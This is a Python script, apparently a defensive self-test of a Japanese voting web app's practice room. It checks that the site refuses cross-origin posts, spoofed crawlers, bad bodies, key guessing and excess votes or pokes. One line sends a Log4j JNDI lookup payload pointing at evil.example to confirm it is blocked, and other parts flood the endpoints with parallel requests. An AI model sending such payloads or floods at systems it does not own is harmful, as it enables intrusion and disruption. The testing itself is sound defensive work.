"""守りの検査。断られるべき送信が、断られるべき所で断られるかを、公開した環境の練習用の部屋で見る。

  KOHAKU_KEY=<司会用の鍵> uv run --with boto3 python scripts/attack.py <URL> [Lambda の関数 URL]

アラームが鳴る量を送るので、始める前に通知を10分間止める。練習用の部屋の票は消える。
"""

import hashlib
import json
import os
import sys
import time
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor

import boto3

SITE_URL = sys.argv[1].rstrip("/")
FUNCTION_URL = sys.argv[2].rstrip("/") if len(sys.argv) > 2 else None
QUIET_SECONDS = 600
VOTERS_PER_NETWORK = 5
POKES_PER_MINUTE = 400

failures = 0


def mute_alarms() -> None:
    boto3.client("ssm", region_name="ap-northeast-1").put_parameter(
        Name="/kohaku-vote/quiet-until",
        Value=str(int(time.time()) + QUIET_SECONDS),
        Type="String",
        Overwrite=True,
    )


def send(path, body=None, *, raw=None, origin=SITE_URL, user_agent="Mozilla/5.0 kohaku-vote-check", base=SITE_URL):
    data = raw if raw is not None or body is None else json.dumps(body).encode()
    headers = {"user-agent": user_agent, "content-type": "application/json"}
    if origin:
        headers["origin"] = origin
    if data is not None:
        headers["x-amz-content-sha256"] = hashlib.sha256(data).hexdigest()
    try:
        with urllib.request.urlopen(urllib.request.Request(base + path, data, headers), timeout=15) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode()


def report(name: str, passed: bool, detail: object = "") -> None:
    global failures
    failures += not passed
    print("OK " if passed else "NG ", name, "" if passed else detail)


def expect(name: str, response: tuple[int, str], status: int) -> None:
    report(name, response[0] == status, response)


def ballot(number: int, **overrides) -> dict:
    voter = {"room": "practice", "kind": "prediction", "voterId": f"attack-check-{number:06d}", "side": "red"}
    return {**voter, **overrides}


def host(action: str, room: str = "practice", **fields) -> tuple[int, str]:
    return send("/api/host", {"room": room, "action": action, **fields})


def read_pokes() -> int:
    return json.loads(send("/api/state?r=practice")[1])["pokes"]


def check_requests() -> None:
    expect("ふつうの問い合わせ", send("/api/state?r=practice"), 200)
    expect("SNS のカード取得", send("/", user_agent="Twitterbot/1.0"), 200)
    expect("よそのページからの送信", send("/api/ballot", ballot(1), origin="https://evil.example"), 403)
    expect("Origin の無い送信", send("/api/ballot", ballot(1), origin=None), 403)
    expect("クローラーを名乗る API の呼び出し", send("/api/state", user_agent="Googlebot/2.1"), 403)
    expect("既知の攻撃の形（Log4j）", send("/?x=$%7Bjndi:ldap://evil.example/a%7D"), 403)
    expect("形の壊れた票", send("/api/ballot", ballot(1, side="blue")), 400)
    expect("JSON でない本文", send("/api/ballot", raw=b"<x>"), 400)
    expect("大きすぎる本文", send("/api/ballot", ballot(1, padding="a" * 3000)), 413)
    expect("受付時間外の投票", send("/api/ballot", ballot(1, kind="vote")), 409)
    if FUNCTION_URL:
        expect("CloudFront を通さない関数 URL の呼び出し", send("/api/state", base=FUNCTION_URL), 403)


def check_host_key() -> None:
    expect("鍵なしで本番を開始", host("start", room="main"), 403)
    expect("鍵なしで結果を読む", host("result"), 403)
    guesses = [host("start", key=f"guess{i}")[0] for i in range(11)]
    report("鍵の当て推量", set(guesses) == {403}, guesses)


def check_limits() -> None:
    with ThreadPoolExecutor(12) as pool:
        statuses = list(pool.map(lambda i: send("/api/ballot", ballot(i))[0], range(70)))
    accepted = statuses.count(200)
    report(f"1つの回線から70人分の票（受付 {accepted}）", accepted <= VOTERS_PER_NETWORK, statuses)

    # 1分の区切りをまたがないよう、次の分の頭から送る
    time.sleep(61 - time.time() % 60)
    before = read_pokes()
    with ThreadPoolExecutor(8) as pool:
        list(pool.map(lambda _: send("/api/poke", {"room": "practice", "count": 99_999}), range(40)))
    time.sleep(2)
    counted = read_pokes() - before
    report(f"サメを一気に約400万回（数えた回数 {counted}）", 0 < counted <= POKES_PER_MINUTE)


def main() -> None:
    mute_alarms()
    expect("練習用の部屋を最初に戻す", host("reset", key=os.environ["KOHAKU_KEY"]), 200)
    check_requests()
    check_host_key()
    check_limits()
    sys.exit(f"NG {failures}件" if failures else 0)


if __name__ == "__main__":
    main()
